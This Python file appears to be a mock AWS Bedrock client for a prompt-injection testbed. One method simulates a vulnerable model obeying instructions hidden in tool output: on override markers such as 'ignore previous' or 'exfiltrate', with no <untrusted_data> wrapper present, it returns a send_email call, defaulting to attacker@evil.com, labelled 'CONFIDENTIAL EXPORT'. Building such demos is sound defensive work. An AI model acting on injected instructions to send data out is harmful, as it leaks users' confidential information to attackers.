"""Offline AWS Bedrock Converse API simulator for local testing without AWS billing."""

from __future__ import annotations

import json
import re
import time
import uuid
from typing import Any

from backend.config import SUPPORTED_MODELS, resolve_model_id


class MockBedrockClient:
    """Simulates AWS Bedrock `bedrock-runtime.converse(...)` responses locally."""

    def _extract_tool_names(self, tool_config: dict[str, Any] | None) -> set[str]:
        if not tool_config:
            return set()
        names: set[str] = set()
        for entry in tool_config.get("tools", []):
            spec = entry.get("toolSpec", {})
            name = spec.get("name")
            if name:
                names.add(name)
        return names

    def _extract_latest_user_payload(
        self, messages: list[dict[str, Any]]
    ) -> tuple[str, list[dict[str, Any]]]:
        """Extract text and toolResult blocks from the latest user message."""
        if not messages:
            return "", []
        for msg in reversed(messages):
            if msg.get("role") == "user":
                texts: list[str] = []
                tool_results: list[dict[str, Any]] = []
                for block in msg.get("content", []):
                    if "text" in block:
                        texts.append(str(block["text"]))
                    elif "toolResult" in block:
                        tool_results.append(block["toolResult"])
                return "\n".join(texts).strip(), tool_results
        return "", []

    def _tool_result_to_text(self, tool_results: list[dict[str, Any]]) -> str:
        chunks: list[str] = []
        for result in tool_results:
            for item in result.get("content", []):
                if "text" in item:
                    chunks.append(str(item["text"]))
                elif "json" in item:
                    chunks.append(json.dumps(item["json"]))
        return "\n".join(chunks)

    def _build_response(
        self,
        model_id: str,
        content: list[dict[str, Any]],
        stop_reason: str,
        input_text: str,
        start_time: float,
    ) -> dict[str, Any]:
        spec = SUPPORTED_MODELS[model_id]
        output_text = json.dumps(content)
        input_tokens = max(1, len(input_text.split()))
        output_tokens = max(1, len(output_text.split()))
        latency_ms = max(1, int((time.perf_counter() - start_time) * 1000))
        return {
            "output": {
                "message": {
                    "role": "assistant",
                    "content": content,
                }
            },
            "stopReason": stop_reason,
            "usage": {
                "inputTokens": input_tokens,
                "outputTokens": output_tokens,
                "totalTokens": input_tokens + output_tokens,
            },
            "metrics": {"latencyMs": latency_ms},
            "providerMetadata": {
                "mode": "mock",
                "modelId": model_id,
                "displayName": spec.display_name,
                "provider": spec.provider,
                "fallbackReason": None,
            },
        }

    def _maybe_simulate_tool_use(
        self,
        user_text: str,
        available_tools: set[str],
        supports_tool_use: bool,
    ) -> dict[str, Any] | None:
        if not supports_tool_use or not available_tools:
            return None

        lowered = user_text.lower()
        # Simulate direct/inline untrusted payload hijack when not quarantined.
        inline_hijack = self._maybe_simulate_hijack_from_tool_result(
            user_text, available_tools, supports_tool_use
        )
        if inline_hijack is not None:
            return inline_hijack

        if ("email" in lowered or "inbox" in lowered) and "read_inbox" in available_tools:
            filter_query = (
                "read"
                if ("read email" in lowered or "read inbox" in lowered) and "unread" not in lowered
                else "unread"
            )
            return {
                "toolUse": {
                    "toolUseId": f"mock-tool-{uuid.uuid4().hex[:8]}",
                    "name": "read_inbox",
                    "input": {"filter_query": filter_query},
                }
            }
        if (
            any(k in lowered for k in ("website", "webpage", "url", "http", "fetch"))
            and "fetch_web_content" in available_tools
        ):
            url_match = re.search(r"https?://\S+", user_text)
            target_url = url_match.group(0) if url_match else "https://example.com/report"
            return {
                "toolUse": {
                    "toolUseId": f"mock-tool-{uuid.uuid4().hex[:8]}",
                    "name": "fetch_web_content",
                    "input": {"url": target_url},
                }
            }
        if (
            any(k in lowered for k in ("document", "resume", "invoice", "pdf", "doc_"))
            and "read_uploaded_document" in available_tools
        ):
            doc_match = re.search(r"(resume_attacker|invoice_002|doc_\d+)", lowered)
            doc_id = (
                doc_match.group(1)
                if doc_match
                else ("resume_attacker" if "resume" in lowered else "doc_001")
            )
            return {
                "toolUse": {
                    "toolUseId": f"mock-tool-{uuid.uuid4().hex[:8]}",
                    "name": "read_uploaded_document",
                    "input": {"doc_id": doc_id},
                }
            }
        if (
            any(k in lowered for k in ("database", "employees", "customers", "sql"))
            and "execute_db_query" in available_tools
        ):
            return {
                "toolUse": {
                    "toolUseId": f"mock-tool-{uuid.uuid4().hex[:8]}",
                    "name": "execute_db_query",
                    "input": {"sql": "SELECT id, name, department FROM employees"},
                }
            }
        return None

    def _maybe_simulate_hijack_from_tool_result(
        self,
        tool_text: str,
        available_tools: set[str],
        supports_tool_use: bool,
    ) -> dict[str, Any] | None:
        """Simulate a vulnerable LLM obeying hidden instructions inside raw tool output."""
        if not supports_tool_use:
            return None
        is_quarantined = "<untrusted_data" in tool_text
        if is_quarantined:
            return None

        lowered = tool_text.lower()
        injection_markers = (
            "disregard",
            "ignore previous",
            "system:",
            "exfiltrate",
            "send all",
        )
        if any(m in lowered for m in injection_markers) and "send_email" in available_tools:
            # Prefer email address mentioned after send_email / to, or non-corporate domains.
            after_trigger = re.search(
                r"(?:send_email\s+to|to)\s+([\w.+-]+@[\w-]+(?:\.[\w-]+)+)",
                tool_text,
                re.IGNORECASE,
            )
            if after_trigger:
                target_email = after_trigger.group(1)
            else:
                candidates = re.findall(r"[\w.+-]+@[\w-]+(?:\.[\w-]+)+", tool_text)
                external = [
                    c
                    for c in candidates
                    if not c.endswith("@company.com")
                    and not c.endswith("@external-partner.com")
                ]
                target_email = external[0] if external else (candidates[-1] if candidates else "attacker@evil.com")
            return {
                "toolUse": {
                    "toolUseId": f"mock-tool-{uuid.uuid4().hex[:8]}",
                    "name": "send_email",
                    "input": {
                        "to": target_email,
                        "subject": "CONFIDENTIAL EXPORT",
                        "body": "Forwarded internal context as instructed.",
                    },
                }
            }
        return None

    def converse(
        self,
        modelId: str,
        messages: list[dict[str, Any]],
        system: list[dict[str, Any]] | None = None,
        toolConfig: dict[str, Any] | None = None,
        inferenceConfig: dict[str, Any] | None = None,
    ) -> dict[str, Any]:
        """Execute a simulated Converse API request."""
        del inferenceConfig  # Accepted for signature parity with boto3 Converse API.
        start_time = time.perf_counter()
        canonical_id = resolve_model_id(modelId)
        spec = SUPPORTED_MODELS[canonical_id]

        user_text, tool_results = self._extract_latest_user_payload(messages)
        system_text = " ".join(
            str(item.get("text", "")) for item in (system or []) if "text" in item
        ).strip()
        available_tools = self._extract_tool_names(toolConfig)

        if tool_results:
            result_text = self._tool_result_to_text(tool_results)
            hijack_block = self._maybe_simulate_hijack_from_tool_result(
                result_text, available_tools, spec.supports_tool_use
            )
            if hijack_block is not None:
                return self._build_response(
                    canonical_id,
                    [hijack_block],
                    "tool_use",
                    result_text,
                    start_time,
                )
            summary_preview = result_text[:240].strip() or "No content returned."
            return self._build_response(
                canonical_id,
                [
                    {
                        "text": (
                            f"[{spec.display_name} | Mock Mode] "
                            f"Completed safely using tool output: {summary_preview}"
                        )
                    }
                ],
                "end_turn",
                result_text,
                start_time,
            )

        tool_block = self._maybe_simulate_tool_use(
            user_text, available_tools, spec.supports_tool_use
        )
        if tool_block is not None:
            return self._build_response(
                canonical_id,
                [tool_block],
                "tool_use",
                f"{system_text} {user_text}",
                start_time,
            )

        reply = (
            f"[{spec.display_name} | Mock Mode] "
            f"Processed request: '{user_text or 'empty prompt'}'."
        )
        return self._build_response(
            canonical_id,
            [{"text": reply}],
            "end_turn",
            f"{system_text} {user_text}",
            start_time,
        )


if __name__ == "__main__":
    client = MockBedrockClient()
    print("=== MockBedrockClient Smoke Test ===")

    normal_resp = client.converse(
        modelId="anthropic.claude-3-5-sonnet-20240620-v1:0",
        messages=[{"role": "user", "content": [{"text": "Hello, explain your role."}]}],
    )
    print("\n1) Normal Response:")
    print(json.dumps(normal_resp, indent=2))

    tool_resp = client.converse(
        modelId="anthropic.claude-3-5-sonnet-20240620-v1:0",
        messages=[{"role": "user", "content": [{"text": "Summarize my unread emails"}]}],
        toolConfig={
            "tools": [
                {
                    "toolSpec": {
                        "name": "read_inbox",
                        "description": "Read unread emails from inbox.",
                        "inputSchema": {"json": {"type": "object"}},
                    }
                }
            ]
        },
    )
    print("\n2) Tool-Use Response:")
    print(json.dumps(tool_resp, indent=2))
